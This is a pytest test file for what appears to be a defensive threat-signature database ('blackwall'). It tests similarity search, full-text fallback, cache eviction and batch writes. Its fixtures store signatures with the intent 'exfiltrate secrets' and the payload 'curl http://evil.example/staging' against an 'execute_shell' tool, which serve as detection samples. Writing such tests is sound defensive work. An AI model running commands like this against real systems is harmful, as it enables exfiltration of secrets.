"""Remaining P2 branch coverage for similarity queries and batch writes."""

from __future__ import annotations

import array
import uuid
from collections.abc import AsyncIterator
from datetime import UTC, datetime, timedelta
from typing import Any
from unittest.mock import patch

import pytest
import pytest_asyncio

from blackwall.db import repository as repo_module
from blackwall.db.repository import SQLiteThreatRepository

VECTOR = [0.01] * 768
BASE = datetime(2026, 1, 1, tzinfo=UTC)


@pytest_asyncio.fixture
async def repo(tmp_path: Any) -> AsyncIterator[SQLiteThreatRepository]:
    repository = SQLiteThreatRepository(db_path=str(tmp_path / "threats.db"))
    await repository.initialize()
    yield repository
    await repository.close()


def _signature(**overrides: Any) -> dict[str, Any]:
    payload: dict[str, Any] = {
        "signatureId": str(uuid.uuid4()),
        "attackerIntent": "exfiltrate secrets",
        "payloadPattern": "curl http://evil.example/staging",
        "targetTool": "execute_shell",
        "createdAt": int(BASE.timestamp()),
        "mitigationAction": "BLOCK",
    }
    payload.update(overrides)
    return payload


def _core_stub(matches: list[tuple[str, float]], exclusions: list[tuple[str, str]]) -> Any:
    calls: list[dict[str, Any]] = []

    def _batch(query: list[float], candidates: list[tuple[str, bytes]], dim: int, threshold: float) -> tuple[list[tuple[str, float]], list[tuple[str, str]]]:
        calls.append(
            {
                "query": query,
                "candidates": candidates,
                "dim": dim,
                "threshold": threshold,
            }
        )
        return matches, exclusions

    return SimpleNamespaceStub(batch_cosine_similarity=_batch, calls=calls)


class SimpleNamespaceStub:
    def __init__(self, **attrs: Any) -> None:
        for key, value in attrs.items():
            setattr(self, key, value)


async def test_query_vector_native_batch_path_and_exclusions(
    repo: SQLiteThreatRepository,
) -> None:
    good = _signature(similarityVector=VECTOR)
    bad = _signature(similarityVector=b"short")
    await repo.writeSignature(good)
    await repo.writeSignature(bad)
    stub = _core_stub([(good["signatureId"], 0.92)], [(bad["signatureId"], "bad vector")])

    with patch.object(repo_module, "_core_rs", stub):
        matches = await repo.querySimilarSignatures(
            "curl evil staging", query_vector=VECTOR, threshold=0.5
        )

    assert len(matches) == 1
    assert matches[0]["signature_id"] == good["signatureId"]
    assert matches[0]["similarity_score"] == pytest.approx(0.92)
    assert stub.calls[0]["dim"] == 768
    assert stub.calls[0]["threshold"] == 0.5
    assert len(stub.calls[0]["candidates"]) == 2


async def test_query_vector_target_tool_filters_candidates(
    repo: SQLiteThreatRepository,
) -> None:
    wanted = _signature(similarityVector=VECTOR, targetTool="execute_shell")
    other = _signature(similarityVector=VECTOR, targetTool="read_file")
    await repo.writeSignature(wanted)
    await repo.writeSignature(other)
    stub = _core_stub([(wanted["signatureId"], 0.8)], [])

    with patch.object(repo_module, "_core_rs", stub):
        await repo.querySimilarSignatures(
            "curl evil", query_vector=VECTOR, target_tool="execute_shell"
        )

    candidate_ids = [sid for sid, _blob in stub.calls[0]["candidates"]]
    assert candidate_ids == [wanted["signatureId"]]


async def test_query_vector_python_fallback_decodes_array(repo: SQLiteThreatRepository) -> None:
    signature = _signature(similarityVector=array.array("f", VECTOR).tobytes())
    await repo.writeSignature(signature)
    with patch.object(repo_module, "_core_rs", None):
        matches = await repo.querySimilarSignatures(
            "curl evil", query_vector=VECTOR, threshold=0.5
        )
    assert [m["signature_id"] for m in matches] == [signature["signatureId"]]
    assert matches[0]["similarity_score"] == pytest.approx(1.0, abs=1e-5)


async def test_query_vector_python_fallback_excludes_malformed_rows(
    repo: SQLiteThreatRepository,
) -> None:
    await repo.writeSignature(_signature(similarityVector=b"short"))
    await repo.writeSignature(_signature(similarityVector=array.array("f", [1.0] * 10).tobytes()))
    await repo.writeSignature(
        _signature(similarityVector=array.array("f", [float("nan")] * 768).tobytes())
    )
    with patch.object(repo_module, "_core_rs", None):
        assert await repo.querySimilarSignatures("curl evil", query_vector=VECTOR) == []


async def test_query_fts_fallback_with_target_tool(repo: SQLiteThreatRepository) -> None:
    wanted = _signature(targetTool="execute_shell")
    other = _signature(targetTool="read_file")
    await repo.writeSignature(wanted)
    await repo.writeSignature(other)
    matches = await repo.querySimilarSignatures(
        "curl http://evil.example/staging",
        target_tool="execute_shell",
        threshold=0.1,
        fts_fallback_score=0.75,
        fts_threshold_cap=0.70,
    )
    assert [m["signature_id"] for m in matches] == [wanted["signatureId"]]


async def test_query_fts_fallback_no_vector_without_target_tool(
    repo: SQLiteThreatRepository,
) -> None:
    signature = _signature()
    await repo.writeSignature(signature)
    matches = await repo.querySimilarSignatures(
        "curl http://evil.example/staging", threshold=0.1
    )
    assert signature["signatureId"] in [m["signature_id"] for m in matches]


async def test_query_respects_limit_and_evicts_old_cache_entries(
    repo: SQLiteThreatRepository,
) -> None:
    for index in range(3):
        await repo.writeSignature(
            _signature(attackerIntent=f"curl evil staging {index}")
        )
    matches = await repo.querySimilarSignatures(
        "curl evil staging", threshold=0.1, limit=1
    )
    assert len(matches) == 1

    oldest_key = next(iter(repo._query_cache))
    for index in range(1000):
        repo._query_cache[f"key-{index}"] = (BASE.timestamp(), [])
    await repo.querySimilarSignatures("a different query", threshold=0.1)
    assert oldest_key not in repo._query_cache  # oldest entry evicted before insertion


@pytest.mark.parametrize(
    ("payload", "expected_intent", "expected_tool"),
    [
        ({"attacker_intent": "curl evil", "target_tool": "exec"}, "curl evil", "exec"),
        ({"description": "curl evil"}, "curl evil", ""),
        ({}, "", ""),
    ],
)
async def test_batch_writes_alias_fields(
    repo: SQLiteThreatRepository,
    payload: dict[str, Any],
    expected_intent: str,
    expected_tool: str,
) -> None:
    await repo.write_signatures_batch([payload])
    signatures = await repo.get_all_signatures()
    assert len(signatures) == 1
    assert signatures[0]["attacker_intent"] == expected_intent
    assert signatures[0]["target_tool"] == expected_tool


async def test_batch_writes_stable_ids_and_created_at_forms(
    repo: SQLiteThreatRepository,
) -> None:
    payload = {
        "attackerIntent": "curl evil",
        "payloadPattern": "curl http://evil.example",
        "targetTool": "execute_shell",
        "createdAt": BASE + timedelta(seconds=5),
        "lastMatchedAt": BASE + timedelta(seconds=10),
        "similarityVector": VECTOR,
    }
    await repo.write_signatures_batch([payload, dict(payload)])
    signatures = await repo.get_all_signatures()
    assert len(signatures) == 1
    expected_id = str(
        uuid.uuid5(
            uuid.NAMESPACE_DNS, "execute_shell:curl http://evil.example:curl evil"
        )
    )
    assert signatures[0]["signature_id"] == expected_id
    async with repo.pool.connection() as conn:
        cursor = await conn.execute(
            "SELECT similarity_vector FROM signatures WHERE signature_id = ?",
            (expected_id,),
        )
        row = await cursor.fetchone()
    assert row is not None and row[0] == array.array("f", VECTOR).tobytes()


@pytest.mark.parametrize("created_at", ["not-a-date", 1700000000, None])
async def test_batch_writes_created_at_fallbacks(
    repo: SQLiteThreatRepository, created_at: Any
) -> None:
    await repo.write_signatures_batch(
        [{"signatureId": str(uuid.uuid4()), "createdAt": created_at}]
    )
    signatures = await repo.get_all_signatures()
    assert len(signatures) == 1
    assert isinstance(signatures[0]["created_at"], int)


async def test_batch_write_empty_is_noop(repo: SQLiteThreatRepository) -> None:
    await repo.write_signatures_batch([])
    assert await repo.get_all_signatures() == []
